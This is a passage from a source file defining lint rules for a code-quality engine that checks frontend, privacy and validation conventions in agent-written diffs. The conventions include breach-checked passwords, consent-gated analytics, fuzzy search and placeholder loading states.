            "*.test.*", "*.spec.*", "*.stories.*", "*.min.js",
            "**/tests/**", "tests/**", "**/__tests__/**", "__tests__/**",
            "**/dist/**", "dist/**", "**/build/**", "build/**",
            "**/node_modules/**", "node_modules/**", "**/vendor/**", "vendor/**",
        ],
        scope: "file",
        stage: "diff",
        // A bare statement: the call is not assigned, returned, or tested. execCommand
        // returns a boolean saying whether the copy happened, and this shape discards it.
        pattern: "^[\\t ]*document\\.execCommand\\([\"']copy[\"']\\)\\s*;",
        absent: "enigma:allow-unchecked-copy",
        message: "The clipboard fallback's result is discarded. `document.execCommand(\"copy\")` RETURNS whether the copy happened - it fails silently under a clipboard-guard extension, in a cross-origin frame, and without a user gesture - so a button that flashes a tick after calling it is telling the reader something it never checked, and they find out on paste. Test the return value and show the confirmation only when it is true. While you are there: give the scratch textarea `position: fixed` and `opacity: 0`, because appending a visible one scrolls the page to the bottom on every copy. Mark the line `enigma:allow-unchecked-copy` where the outcome genuinely does not matter (frontend-policy).",
        severity: "warn",
        skill: "frontend-policy",
    },
    {
        id: "fe-relative-time-hand-rolled",
        label: "Relative time computed by hand",
        files: ["*.ts", "*.tsx", "*.js", "*.jsx", "*.astro", "*.vue", "*.svelte"],
        excludeFiles: [
            "*.test.*", "*.spec.*", "*.stories.*", "*.min.js",
            "**/tests/**", "tests/**", "**/__tests__/**", "__tests__/**",
            "**/dist/**", "dist/**", "**/build/**", "build/**",
            "**/node_modules/**", "node_modules/**", "**/vendor/**", "vendor/**",
        ],
        scope: "file",
        stage: "diff",
        // A millisecond difference divided into units - the shape every hand-rolled
        // "3 hours ago" has, and one a real formatter never needs.
        pattern: "(?:Date\\.now\\(\\)|getTime\\(\\))[^\\n]{0,60}-[^\\n]{0,60}\\/\\s*(?:1000|60000|3600000|86400000|1000\\s*\\*)",
        absent: "@enigmax/utils|RelativeTime|relativeTimeView|relative-time-element|Intl\\.RelativeTimeFormat|date-fns|dayjs|luxon|moment|enigma:allow-manual-relative-time",
        message: "\"3 hours ago\" computed from a millisecond difference. Three things this misses: it is English-only, where `Intl.RelativeTimeFormat` speaks the reader's language; it renders once and then goes stale, so a page left open says \"3 hours ago\" tomorrow; and a timestamp with no zone (`2026-08-13 22:41:00` out of a date column) is read as LOCAL time by `new Date()`, which puts every reader away from the server hours out - silently, because a wrong time is still a valid one. `enigma add relative-time` (@enigmax/utils) handles all three and renders the absolute date as a fallback, so a server render and a reader without JavaScript still see a real date. Mark the line `enigma:allow-manual-relative-time` when the arithmetic is the point.",
        severity: "warn",
        skill: "frontend-policy",
    },
    {
        id: "sec-password-breach-check",
        label: "A new password is checked against the breach corpus",
        files: ["*.tsx", "*.jsx", "*.vue", "*.svelte", "*.astro", "*.html", "*.htm", "*.ts", "*.js"],
        excludeFiles: [
            "*.test.*", "*.spec.*", "**/tests/**", "**/__tests__/**", "**/stories/**", "*.stories.*", "*.min.js",
            "**/dist/**", "**/build/**", "**/_build/**", "**/node_modules/**", "**/vendor/**",
            "dist/**", "build/**", "_build/**", "node_modules/**", "vendor/**",
        ],
        scope: "file",
        // `autocomplete="new-password"` is the spec's own marker for a password being CREATED -
        // sign-up, reset confirmation, change password - and never appears on a sign-in form
        // (that one is `current-password`). So it selects exactly the screens where the check
        // belongs, with no path guessing. Any mention of the check anywhere in the file clears
        // it, including a call into a shared hook whose name carries `pwned`/`breach`.
        pattern: "autocomplete=\\{?[\"']new-password[\"']",
        absent: "pwnedpasswords|haveibeenpwned|hibp|pwned|breach|enigma:allow-no-breach-check",
        message: "A password is created here with no breach check. Length and symbol rules do not stop a password that is already in a credential-stuffing list. Check it against Have I Been Pwned's Pwned Passwords range API - free, no key, and the password never leaves the client: SHA-1 it, uppercase the hex, GET https://api.pwnedpasswords.com/range/<first 5 chars> with `Add-Padding: true`, and look for the remaining 35 characters in the `SUFFIX:COUNT` lines. `enigma add password-breach` (@enigmax/utils) is exactly that call, with the padding header, the decoy entries rejected and the range responses cached. Debounce it as the user types, abort the in-flight request when the value changes, repeat the check server-side on submit, and fail OPEN if the lookup errors so an outage never blocks a signup. For a flow that genuinely cannot reach it, add an `enigma:allow-no-breach-check` note (security-policy).",
        severity: "block",
        skill: "security-policy",
    },
    {
        id: "sec-password-identity-match",
        label: "A new password is not the account's own identity",
        files: ["*.tsx", "*.jsx", "*.vue", "*.svelte", "*.astro", "*.html", "*.htm", "*.ts", "*.js"],
        excludeFiles: [
            "*.test.*", "*.spec.*", "**/tests/**", "**/__tests__/**", "**/stories/**", "*.stories.*", "*.min.js",
            "**/dist/**", "**/build/**", "**/_build/**", "**/node_modules/**", "**/vendor/**",
            "dist/**", "build/**", "_build/**", "node_modules/**", "vendor/**",
        ],
        scope: "file",
        // The twin of sec-password-breach-check over the same selector, for the same reason the
        // name rules are two: one `absent` cannot express "breach check AND identity check", and
        // a file that does one is routinely missing the other. Same precision inheritance -
        // `autocomplete="new-password"` marks a password being CREATED and nothing else.
        // The `absent` set is deliberately NOT `email|username`: every sign-up form on earth
        // mentions both, so keying on them would clear the rule everywhere it matters. It clears
        // only on evidence of a COMPARISON - zxcvbn fed the user's own inputs (advisory, but a
        // form gating on its score is a real implementation), Django's similarity validator, a
        // helper named for the check, or password and an identifier on the same line either side
        // of an equality/containment operator.
        pattern: "autocomplete=\\{?[\"']new-password[\"']",
        absent: "userInputs|user_inputs|UserAttributeSimilarity|sameAs(?:Email|Username|Identity)|matchesIdentity|containsIdentity|identityMatch|notIdentity|personalInfo|(?:password|passwd|pwd)[^\\n]{0,60}(?:===|==|!==|\\.includes\\(|\\.indexOf\\(|\\.startsWith\\(|localeCompare)[^\\n]{0,60}(?:email|username|user_?name|handle)|(?:email|username|user_?name|handle)[^\\n]{0,60}(?:===|==|!==|\\.includes\\(|\\.indexOf\\(|\\.startsWith\\(|localeCompare)[^\\n]{0,60}(?:password|passwd|pwd)|enigma:allow-identity-password",
        message: "A password is created here with nothing stopping it from being the account's own identity. `Fjrg2007` for the user `fjrg2007` is one guess for anyone who knows the email address. Refuse a candidate that equals, contains (4 characters or more), or closely resembles the email, its local part, the username, the display name or the site name - comparing NORMALIZED values on both sides (lowercase, trim, NFKD then strip accents, drop everything that is not a letter or a digit), so `F.J.R.G_2007` and `fjrg2007` are the same string and casing is never a difference. Declare it on the OBJECT schema, since a password field cannot see the email beside it, and run it again on the server where the real identity lives. A strength meter fed `userInputs` scores this badly but is advisory - keep the refusal as its own rule; `enigma add input` (@enigmax/primitives) takes `strength={{ userInputs }}` and reports it. For a flow with no identity to compare against, add an `enigma:allow-identity-password` note (security-policy, validation-policy).",
        severity: "block",
        skill: "security-policy",
    },
    // NOTE: no rule for the navigation conventions - nav entries carrying icons, a long nav
    // grouped into labelled sections, and a Cmd/Ctrl+K command palette once the app has enough
    // to hunt through. All three were measured and rejected; they live in frontend-policy's
    // "Navigation Is Structured, Not A Growing List" and "Search & Filtering" sections only.
    // The signature would have to be DENSITY - a file rendering many destinations - and density
    // does not separate the app shell (where these belong) from a landing page or a docs page
    // (where an icon per link and a palette would both be wrong). Measured over the corpus:
    // 174 UI files, 29 with 8 or more links, and of the 4 with no search affordance every one
    // is marketing or static docs - zero true positives, the same evidence that rejected the
    // no-op-save and pinned-sidebar rules. Keying on a *sidebar*/*nav* filename instead found
    // 2 candidates in the whole corpus, both terminal (ink) menus, so it has no signal either.
    {
        id: "fe-tracking-before-consent",
        label: "Non-essential tracking waits for consent",
        files: ["*.tsx", "*.jsx", "*.vue", "*.svelte", "*.astro", "*.html", "*.htm", "*.ts", "*.js", "*.mts", "*.cts"],
        excludeFiles: [
            "*.test.*", "*.spec.*", "**/tests/**", "**/__tests__/**", "**/stories/**", "*.stories.*", "*.min.js",
            "**/dist/**", "**/build/**", "**/_build/**", "**/node_modules/**", "**/vendor/**",
            "dist/**", "build/**", "_build/**", "node_modules/**", "vendor/**",
        ],
        scope: "file",
        // The loaders and call sites of the common analytics/ads/replay vendors. Each one sets
        // non-essential storage the moment it runs, so what matters is whether ANY consent
        // handling exists in the same file - the gate, a Consent Mode default, or the stored
        // decision being read. `consent` on its own clears it, deliberately generous: this rule
        // catches the snippet pasted straight into the layout, not a considered implementation.
        pattern: "googletagmanager\\.com|google-analytics\\.com|gtag\\(|dataLayer\\.push|connect\\.facebook\\.net|fbq\\(|mixpanel\\.|posthog\\.(?:init|capture)|amplitude\\.(?:init|getInstance)|static\\.hotjar\\.com|clarity\\.ms|cdn\\.segment\\.com",
        absent: "consent|gdpr|cookieBanner|cookie-banner|CookieConsent|enigma:allow-no-consent",
        message: "Analytics, ads or session replay loading with no consent gate in sight. Everything outside the strictly necessary group (session, CSRF, load balancing, the consent record) stays off until the user answers the banner - swapping the cookie for `localStorage` does not change that. Load the vendor only after the stored decision says so (or start in Consent Mode with everything denied and update on accept), make Reject as reachable as Accept, and keep the decision withdrawable. If this file genuinely runs after the gate, add an `enigma:allow-no-consent` note (security-policy, frontend-policy).",
        severity: "block",
        skill: "security-policy",
    },
    {
        id: "fe-no-native-dialog",
        label: "No native browser dialogs",
        files: ["*.tsx", "*.jsx", "*.ts", "*.js", "*.mts", "*.cts", "*.vue", "*.svelte", "*.astro"],
        excludeFiles: ["*.test.*", "*.spec.*", "**/tests/**", "**/__tests__/**"],
        scope: "file",
        // window.(alert|confirm|prompt)( is unambiguously the native dialog (window is browser-only,
        // so no false positive in a Node file). Bare alert/confirm/prompt is matched ONLY with a
        // string-literal arg - native dialogs take a string, while CLI libs (clack/inquirer) and
        // custom design-system dialogs take a {config} object, and an AI `prompt` value is a string
        // that is passed, not called with a string literal. flags:"" is case-sensitive so a
        // capitalized custom <Alert>/Confirm() is not matched; (?<![.\w]) excludes method calls.
        pattern: "\\bwindow\\.(alert|confirm|prompt)\\s*\\(|(?<![.\\w])(alert|confirm|prompt)\\s*\\(\\s*[\"']",
        flags: "",
        message: "Native browser dialog (alert/confirm/prompt) - use a dialog/modal component that matches the page design instead of the browser's built-in. If this confirms a destructive action, use a real confirmation dialog that names what is being deleted; for an irreversible one (delete a repo/account/org, drop data) require type-to-confirm - the user types the exact resource name and the button stays disabled until it matches (frontend-policy).",
        severity: "warn",
        skill: "frontend-policy",
    },
    {
        id: "fe-date-moment",
        label: "Modern date handling (no moment.js)",
        files: ["*.tsx", "*.jsx", "*.vue", "*.svelte", "*.astro"],
        excludeFiles: ["*.test.*", "*.spec.*", "**/tests/**", "**/__tests__/**"],
        scope: "file",
        // Importing moment / moment-timezone. The `from "..."` / `require("...")` specifier is
        // unambiguous (near-zero FP): a quote must sit right before `moment`, so "react-moment"
        // and a prose "...from moment" string do not match, and comment lines are skipped anyway.
        // This is the only regex-gateable slice of the date-display convention - "use
        // <relative-time>" itself is a positive semantic recommendation the engine cannot assert.
        pattern: "from\\s+[\"']moment(?:-timezone)?[\"']|require\\(\\s*[\"']moment(?:-timezone)?[\"']\\s*\\)",
        message: "moment.js is heavy and in maintenance mode. For displaying dates use <relative-time> (@github/relative-time-element) or the native Intl APIs; for date math prefer a lightweight option (date-fns, dayjs, or Temporal) (frontend-policy).",
        severity: "warn",
        skill: "frontend-policy",
    },
    {
        id: "fe-search-fuzzy",
        label: "Fuzzy search for finders (fuse.js)",
        files: ["*.tsx", "*.jsx", "*.vue", "*.svelte", "*.astro"],
        excludeFiles: [
            "*.test.*", "*.spec.*", "*.stories.*", "**/tests/**", "**/__tests__/**",
            "**/dist/**", "dist/**", "**/build/**", "build/**", "**/_build/**", "_build/**",
            "**/.next/**", ".next/**", "**/out/**", "out/**", "**/node_modules/**",
        ],
        scope: "file",
        // A hand-rolled case-insensitive substring finder inside a `.filter(...)`, in the two
        // spellings that are near-certainly a search box. (a) SYMMETRIC: both sides lowercased,
        // which nothing but a case-insensitive text match is written for. (b) ONE-SIDED, where the
        // haystack is lowercased and the needle is a binding NAMED for a search box
        // (search/query/term/keyword/needle) - the name is what replaces the second
        // toLowerCase as evidence, and it is what keeps a plain membership test
        // (`.filter(x => ids.includes(x))`) out. `filter` is deliberately NOT one of those
        // names: `statusFilter`/`activeTagFilter` is the PICKED-VALUE case this rule's own
        // escape hatch exists for, so accepting it would make the rule fire on exactly what
        // it sanctions. It costs no measured hit - every one-sided finding in the corpus is
        // named search/query/needle. Widening to ANY `.filter(....includes(` was measured and
        // rejected: 171 further lines in 124 files, overwhelmingly membership tests.
        pattern: "\\.filter\\((?:[^;]*\\.toLowerCase\\(\\)\\.includes\\([^;]*\\.toLowerCase\\(\\)|[^;]*\\.toLowerCase\\(\\)\\.includes\\(\\s*[\\w.]*(?:search|query|term|keyword|needle)[\\w.]*\\s*\\))",
        // Word-bounded: a bare `fuse` is a substring of "refuse" and "confuse", and this rule
        // BLOCKS - a stray word in a comment silently switching a gate off is the failure mode
        // an escape hatch is supposed to make deliberate.
        absent: "\\bfuse\\b|enigma:allow-substring-search",
        // DIFF stage, and the severity is what this rule is FOR: it shipped as a `warn`, a warn
        // exits 0 and never reaches the model, so the convention it carries has never once been
        // enforced - which is exactly how an agent ships a dashboard full of hand-rolled finders
        // while frontend-policy says to use fuse.js. Blocking at the EDIT stage was not available:
        // MEASURED with the engine's own rule over 4313 UI files of real product repositories,
        // 17 candidate lines in 16 files, 17 findings - a command menu, a combobox, a tag input,
        // a plugin search, a source picker, a project selector, an icon picker, three gateway
        // tables - every one a genuine hand-rolled search box and 0 false positives, but also a
        // backlog an edit-stage block would deny a turn over on every unrelated edit to those
        // files. Against the ADDED lines there is no backlog by construction, so the rule can
        // only fire on a finder the agent just wrote. The one borderline finding (filtering a
        // session list by IP) is exactly what the escape hatch is for. Two of the seventeen are
        // what the word boundary on `fuse` recovered: a tooltip in that file says a call is
        // "refused", which silently cleared the rule for both of its search boxes.
        stage: "diff",
        message: "Hand-rolled substring search. A `.includes()` filter only finds a match the user typed exactly: it misses a typo, a transposition, a missing accent and any word typed out of order, and it cannot rank - so the best match sits wherever the source array happened to put it. Use fuse.js over the already-loaded data (keys per searchable field, `threshold` around 0.3, and re-run it per keystroke - debouncing belongs to the server-backed part, not to an in-memory search). Mark the line `enigma:allow-substring-search` when this is not a free-text search box: filtering by an id, a tag, a status or any value the user picks rather than types, or a project that takes no runtime dependency (dependency-policy) and matches by hand on purpose (frontend-policy).",
        severity: "block",
        skill: "frontend-policy",
    },
    {
        id: "fe-fuse-loose-threshold",
        label: "fuse.js tuned to say \"no results\"",
        files: ["*.tsx", "*.jsx", "*.ts", "*.js", "*.mts", "*.cts", "*.vue", "*.svelte", "*.astro"],
        excludeFiles: [
            "*.test.*", "*.spec.*", "*.stories.*", "**/tests/**", "**/__tests__/**",
            "**/dist/**", "dist/**", "**/build/**", "build/**", "**/node_modules/**",
        ],
        scope: "file",
        // The other half of fe-search-fuzzy, and the failure that rule's own advice produces:
        // fuse.js's default `threshold` is 0.6 (read from the shipped 7.5.0 source), and
        // agents add `ignoreLocation: true` so late matches count, which together match almost
        // anything. MEASURED over 30 settings-page items with title+description keys: "zebra"
        // returned 30 of 30 under defaults plus ignoreLocation, where `threshold: 0.3` plus
        // `minMatchCharLength: 2` returned 0 and still found "Password" for "pasword". A search
        // that never says "no results" is broken in a way no test of the happy path shows.
        //
        // Fires on a construction in a file with no strict threshold (0.4 or below). `absent` is
        // file-wide, so options defined beside the call clear it; options shared from another
        // module take the escape hatch on the call line.
        pattern: "\\bnew\\s+Fuse\\s*[<(]",
        absent: "\\bthreshold\\s*:\\s*(?:0?\\.[0-4]|0(?![.\\d]))|enigma:allow-fuse-threshold",
        // DIFF stage for the reason fe-search-fuzzy is: only a search the agent just wrote can
        // fire it, never one already sitting in the repository.
        stage: "diff",
        message: "fuse.js without a strict `threshold`. Its default is 0.6, and with `ignoreLocation: true` that matches nearly every item - a search for a word that is not there returns the whole list instead of \"No results\". Set `threshold` to about 0.3 (never raise it to make results appear), `minMatchCharLength: 2`, weighted `keys` with the title above long description text, and render an explicit empty state naming the query. Check it with a nonsense query (must return nothing) and a one-letter typo of a real item (must find it). If the options come from a shared module that sets a strict threshold, mark the call line `enigma:allow-fuse-threshold` (frontend-policy).",
        severity: "block",
        skill: "frontend-policy",
    },
    {
        id: "val-email-regex-hand-rolled",
        label: "Email validated by a hand-written regex",
        files: ["*.tsx", "*.jsx", "*.ts", "*.js", "*.mts", "*.cts", "*.mjs", "*.vue", "*.svelte", "*.astro"],
        excludeFiles: [
            "*.test.*", "*.spec.*", "*.stories.*", "**/tests/**", "**/__tests__/**",
            "**/dist/**", "dist/**", "**/build/**", "build/**", "**/node_modules/**",
        ],
        scope: "file",
        // An ANCHORED regex shaped like an email (`^<class>+@<class>+\.`) is a validator, and an
        // agent writes a fresh one per form instead of reusing the project's. The usual shape,
        // /^[^\s@]+@[^\s@]+\.[^\s@]+$/, accepts "user@example.com," - a real report: a form
        // validated its own copy while the rest of the project had a proper check. The anchor is
        // what separates validation from extraction and redaction (PII masks, linkifiers, log
        // scrubbers are unanchored and legitimate). MEASURED over 128669 code files of real
        // repositories on the author's machine: 114 hits, every one a hand-rolled email-shaped
        // validator (one project carried 20+ copies of the same line); the only non-email ones
        // were email-SHAPED formats (NIP-05, Lightning addresses), which is what the marker is for.
        // Git URLs, IRC prefixes and chat JIDs (`[^@/]+@github\.com`, `(\d+)@c\.us`) do not match:
        // the domain part must itself be a quantified class followed by an escaped dot.
        pattern: "\\^\\(?(?:\\[[^\\]\\n]*\\]|\\\\[Sw]|[^\\s\\\\])[+*]\\)?@\\(?(?:\\[[^\\]\\n]*\\]|\\\\[Sw]|[^\\s\\\\])[+*]\\)?\\\\\\.",
        absent: "enigma:allow-email-regex",
        // DIFF stage: the corpus is full of these, so only a validator the agent just wrote fires.
        stage: "diff",
        message: "Email validated with a hand-written regex. Reuse the project's existing email validation (its shared schema or helper - search for it before writing one) or the schema library's own check (`z.string().email()` / `z.email()`, Pydantic `EmailStr`), normalized first (trim, lowercase). The common shape /^[^\\s@]+@[^\\s@]+\\.[^\\s@]+$/ accepts \"user@example.com,\" and a copy per form drifts from the rest. If this IS the one shared validator, or the format is only email-shaped (NIP-05, a Lightning address), mark the line `enigma:allow-email-regex` (validation-policy).",
        severity: "block",
        skill: "validation-policy",
    },
    {
        id: "fe-skeleton-loading",
        label: "Skeletons over blank/spinner loading",
        files: ["*.tsx", "*.jsx"],
        excludeFiles: ["*.test.*", "*.spec.*", "**/tests/**", "**/__tests__/**"],
        scope: "file",
        // JSX only (*.tsx/*.jsx = React/Preact/Solid/RN); other frameworks use their own idioms and
        // file types, so they are never touched by this rule. A whole-component loading guard that
        // returns null or a bare spinner (blank screen until the fetch resolves) - the "page doesn't
        // render until it has data" tell. The return group matches ONLY null / a
        // *Spinner|*Loader|*Loading|CircularProgress element, so `return <Skeleton/>` is NOT matched
        // here - NOT because it is correct (a whole-component return blanks the view either way) but
        // because that shape needs the body read to tell a blanked view from a loader whose whole
        // output is the awaited data, which is fe-view-blanked-while-loading's job at the diff stage.
        // `absent` skips the file when ANY placeholder/skeleton signal
        // is present (skeleton, animate-pulse, shimmer, Suspense, a content-loader lib, <Placeholder>)
        // - the component already renders a placeholder somewhere. Kept to the terse one-line guard for
        // precision (a multi-line block is not matched: precision > recall).
        pattern: SKELETON_GUARD_SRC,
        absent: SKELETON_SIGNAL_SRC,
        message: "Component returns nothing (or only a spinner) while data loads, so the whole page stays blank until the fetch resolves. Render the shell on first paint - nav, headings, card frames, table chrome, filters, and any value you already hold - and skeleton ONLY the region whose data is missing, shaped like the real content with its space reserved so nothing shifts when it lands. A region that does not depend on this request is not loading and must render now (frontend-policy).",
        // BLOCK, changed from warn: this is the rule for the defect users keep reporting (a page
        // that renders nothing until its data arrives), and as a warn it exited 0 - printed to
        // stdout and never fed back to the model, which is precisely why the model kept writing
        // it. Same reasoning as ui-no-em-dash. The pattern is a terse one-line guard cleared by
        // any placeholder signal in the file, so there is no legacy backlog to flag.
        severity: "block",
        skill: "frontend-policy",
    },
    {
        id: "fe-server-first-mutation",
        label: "Optimistic update for a reversible mutation",
        files: ["*.tsx", "*.jsx", "*.vue", "*.svelte"],
        excludeFiles: ["*.test.*", "*.spec.*", "**/tests/**", "**/__tests__/**", "**/dist/**", "dist/**", "**/build/**", "build/**", "**/.next/**", ".next/**", "**/node_modules/**"],
        scope: "file",
        // DIFF stage, and that is the whole reason this rule can exist. Measured over 2762 UI files
        // of real product repositories, 116 of the 140 files that mutate anything hold no optimistic
        // update at all - a legacy backlog an edit-stage rule would fire on forever, which is how a
        // gate teaches people to ignore it. Against the lines a turn ADDED there is no backlog: it
        // fires only on a mutation the agent just wrote.
        stage: "diff",
        fileCheck: "fe-server-first-mutation",
        message: "This mutation waits for the server before it touches the UI: the row is only dropped (or the flag only flipped) after the request resolves, so the interface freezes for the whole round trip on an action that cannot really fail in an interesting way. Apply the change to local state FIRST, then send the request, and on failure restore the value you saved and say what failed - a silent revert is worse than the wait. Where the delete is reversible, prefer acting immediately with an Undo affordance over a confirmation prompt. Mark the line `enigma:allow-server-first` when the server's response is genuinely required before the UI may change (a payment, a server-assigned identifier, an irreversible action) (frontend-policy).",
        severity: "block",
        skill: "frontend-policy",
    },
    {
        id: "fe-mutation-without-optimistic",
        label: "A mutation that leaves the UI waiting",
        files: ["*.tsx", "*.jsx", "*.vue", "*.svelte"],
        excludeFiles: ["*.test.*", "*.spec.*", "**/tests/**", "**/__tests__/**", "**/dist/**", "dist/**", "**/build/**", "build/**", "**/.next/**", ".next/**", "**/node_modules/**"],
        scope: "file",
        // DIFF stage for the same reason as the rule above, and more urgently: the measured
        // backlog is 116 of 140 mutating files with no optimistic update at all, so an
        // edit-stage version of this would fire on almost every UI file forever. Against the
        // lines a turn ADDED there is no backlog - it fires on a handler just written.
        stage: "diff",
        fileCheck: "fe-mutation-without-optimistic",
        message: "This handler sends the mutation and then updates nothing: whatever the user sees has to come back from the server, so the interface sits still for the whole round trip on an action that usually cannot fail in an interesting way. Apply the change to local state FIRST, then send the request, and on failure restore the value you saved and say what failed - a silent revert is worse than the wait. A refetch, a revalidation or a router refresh after the await is the same wait wearing a different name. Mark the line `enigma:allow-server-first` when the response is genuinely required before the UI may change (a payment, a server-assigned identifier, an irreversible action) (frontend-policy).",
        // Warn, not block: waiting is a defect for a save, a toggle or a delete and correct for
        // a payment, and nothing in the file separates them. The sibling rule blocks because it
        // has evidence; this one only has an absence, so it says its piece and gets out of the way.
        severity: "warn",
        skill: "frontend-policy",
    },
    {
        id: "perf-unbounded-fanout",
        label: "Parallel work over a list nobody counted",
        files: ["*.ts", "*.tsx", "*.mts", "*.cts", "*.js", "*.jsx", "*.mjs", "*.cjs"],
        excludeFiles: [
            "*.test.*", "*.spec.*", "**/tests/**", "**/__tests__/**", "**/fixtures/**", "*.min.js", "*.d.ts",
            "**/dist/**", "**/build/**", "**/node_modules/**", "**/vendor/**",
            "dist/**", "build/**", "node_modules/**", "vendor/**",
        ],
        scope: "file",
        // DIFF stage: an existing fan-out has been running in production and is somebody's
        // decision; the one a turn just wrote is the one nobody has counted yet.
        stage: "diff",
        fileCheck: "perf-unbounded-fanout",
        message: "This starts one expensive operation per element of a list whose length nothing here bounds - a process, a socket, a file handle or a database round trip, times however many the glob, the query or the response happened to return. It is fine for the ten items you have in mind and takes the machine down for the fifty thousand it may actually get. Cap the concurrency (a limiter, a `concurrency` option, or process the list in chunks) so the number is a decision instead of an accident, or say why the list is small enough not to need one.",
        severity: "warn",
        skill: "core-engineering-policy",
    },
    {
        id: "fe-textarea-size-bounds",
        label: "Textarea declares a minimum and a maximum size",
        files: ["*.tsx", "*.jsx", "*.vue", "*.svelte", "*.astro", "*.html", "*.htm"],
        excludeFiles: ["*.test.*", "*.spec.*", "**/tests/**", "**/__tests__/**", "**/dist/**", "dist/**", "**/build/**", "build/**", "**/.next/**", ".next/**", "**/node_modules/**"],
        scope: "file",
        // DIFF stage, for the reason the measurement gave: 17 corpus textarea sites carry no upper
        // bound, so an edit-stage rule would report a project's existing forms on every unrelated
        // edit to the same file. Against the lines a change adds there is no backlog, and the rule
        // can be as strict as the convention actually is.
        stage: "diff",
        fileCheck: "fe-textarea-size-bounds",
        message: "A textarea is the only input the user can resize, so it is the only one that can break a layout after it has rendered. Give it both bounds: `rows` (or a min-height) so it never collapses below a usable size, and a max-height so dragging it - or letting it grow with its content - cannot push the page apart. Prefer `resize: vertical` so the column width survives, and put the bounds on the shared Textarea component rather than on each usage. Mark the line `enigma:allow-unbounded-textarea` when the surface owns its viewport (a full-page editor, a code surface) or the design calls for something else (frontend-policy).",
        severity: "block",
        skill: "frontend-policy",
    },
    {
        id: "fe-view-blanked-while-loading",
        label: "Only the waiting region is a placeholder, not the whole view",
        files: ["*.tsx", "*.jsx"],
        excludeFiles: ["*.test.*", "*.spec.*", "**/tests/**", "**/__tests__/**", "**/dist/**", "dist/**", "**/build/**", "build/**", "**/.next/**", ".next/**", "**/node_modules/**"],
        scope: "file",
        // The hole fe-skeleton-loading left open, and the reason the defect kept shipping after that
        // rule went to BLOCK: it matches only `return null` / `return <Spinner/>` and deliberately
        // treats `return <Skeleton/>` as the correct pattern. It is not - a whole-component early
        // return swaps the ENTIRE view for placeholders, so a page whose headings, tabs, filters and
        // card frames never depended on the response still renders as a grey page. The old rule's
        // `absent` makes it worse: any skeleton anywhere in the file clears it, so drawing a
        // full-view skeleton is the one way to satisfy the gate while committing the defect.
        // DIFF stage: 13 of these lived in the corpus BEFORE the condition set was widened - a
        // standing backlog an edit-stage rule would re-report on every unrelated edit to the same
        // file. Current figure, after the widening and the fe-skeleton-loading suppression: 10
        // findings over 7199 files, still 0 false positives.
        stage: "diff",
        fileCheck: "fe-view-blanked-while-loading",
        message: "This loading guard swaps the whole component (an early return) or a whole section (a `{loading ? <Placeholder/> : (...)}` conditional) for a placeholder until the request resolves - a full-page loader with rounded corners, and a jump when the content lands. The elements listed below do not depend on the response and must paint on the first tick: headings, tab bars, filters, search, buttons, table and card chrome, and any value already in hand (a name from the route, a count from the cache). Move the guard INSIDE the region that is actually waiting - render the shell, and skeleton only the rows, the chart or the tiles - or hand the region to a child component that owns its own request. Mark the line `enigma:allow-view-skeleton` when the component genuinely renders nothing but the awaited data (frontend-policy).",
        severity: "block",
        skill: "frontend-policy",
    },
    {
        id: "fe-unbounded-remote-list",
        label: "A list from the server is rendered whole",
        files: ["*.tsx", "*.jsx", "*.vue", "*.svelte", "*.astro"],
        excludeFiles: ["*.test.*", "*.spec.*", "**/tests/**", "**/__tests__/**", "**/dist/**", "dist/**", "**/build/**", "build/**", "**/.next/**", ".next/**", "**/node_modules/**"],
        scope: "file",
        // The ask: "el modelo no lo integra si no se lo pides". Infinite scroll and pagination
        // live in frontend-policy, a skill that is read when it happens to be, so a screen that
        // will hold thousands of rows ships rendering every one. This is that rule at the tier
        // where it cannot be skipped.
        //
        // MEASURED over 1345 component files of references/repos + packages + apps: 0 findings,
        // 0 false positives, and it fires on both synthetic positives. THE RECALL IS THE HONEST
        // CAVEAT and it is why the skill still owns the convention: only ONE file in that corpus
        // binds a fetched collection in a shape a file-local check can see. Mature apps read
        // their lists through a custom hook or take them as a prop, and the fetch is then several
        // hops away - unknowable from the one file the engine is given. What this DOES cover is
        // the shape an agent writes when it is asked for a screen: fetch and render in the same
        // component, which is exactly the case the report was about.
        //
        // The first cut asked only "does the file fetch" and "does the file map", and flagged 76
        // files - nearly all of them mapping a module constant (STEPS.map) in a component that
        // fetched something unrelated. Tying the rendered list to the binding that produced it is
        // the whole precision story.
        stage: "diff",
        fileCheck: "fe-unbounded-remote-list",
        message: "This list comes from the server and every row of it is rendered, so the screen is only as fast as the smallest dataset anyone tested it with. Bound it: ask the server for a page (cursor or offset) and load the next one as the user reaches the end - virtualized infinite scroll is the default, explicit pagination the deliberate exception when the design or the user calls for it. Whichever you pick, the list needs its loading, empty and end-of-list states. Mark the line `enigma:allow-unbounded-list` when the collection is bounded by construction and say what bounds it (frontend-policy, database-expert).",
        severity: "block",
        skill: "frontend-policy",
    },
    {
        id: "fe-picker-without-server-search",
        label: "A picker over server data searches the server",
        files: ["*.tsx", "*.jsx", "*.vue", "*.svelte", "*.astro"],
        excludeFiles: ["*.test.*", "*.spec.*", "**/tests/**", "**/__tests__/**", "**/fixtures/**", "**/dist/**", "dist/**", "**/build/**", "build/**", "**/.next/**", ".next/**", "**/node_modules/**"],
        scope: "file",
        // The report: "selectores que no tienen buscador integrado, por ejemplo un selector de
        // proyectos donde puede haber infinitos proyectos, es una UX/UI pesima". A collection
        // read from the server and handed whole to a picker is two defects at once: every
        // option is fetched and held, and the user scrolls a menu for a name they could type.
        // Same precision story as fe-unbounded-remote-list: the options must be the SAME name a
        // remote read produced, so a select over a literal or a module constant never matches.
        // MEASURED over 1582 component files of references/repos + packages + apps: 0 findings,
        // 0 false positives, all four synthetic shapes caught. Recall carries the same caveat:
        // a list arriving through a custom hook or a prop is invisible to a file-local check,
        // which is why frontend-policy and the data-at-scale check still own the convention.
        stage: "diff",
        fileCheck: "fe-picker-without-server-search",
        message: "These picker options are a collection read from the server and handed over whole: every project, user or customer is fetched and held to fill one dropdown, and the user scrolls it for a name they could type. A picker over data users create without limit has a search field built in and the search runs on the server: `<Select load={({ query, cursor, signal }) => api.search({ query, cursor, signal })} />` from @enigmax/primitives (debounced, stale requests cancelled, paged, the chosen value keeps its label), with a list endpoint that takes the query and a cursor (backend-policy). A fixed `limit` is not a fix - it hides the 101st entry. Mark the line `enigma:allow-unbounded-picker` when the set is capped by the product and say what caps it (frontend-policy).",
        severity: "block",
        skill: "frontend-policy",
    },
    {
        id: "fe-load-more-button",
        label: "The next page loads on scroll, not on a click",
        files: ["*.tsx", "*.jsx", "*.vue", "*.svelte", "*.astro", "*.html", "*.ts", "*.js"],
        excludeFiles: [
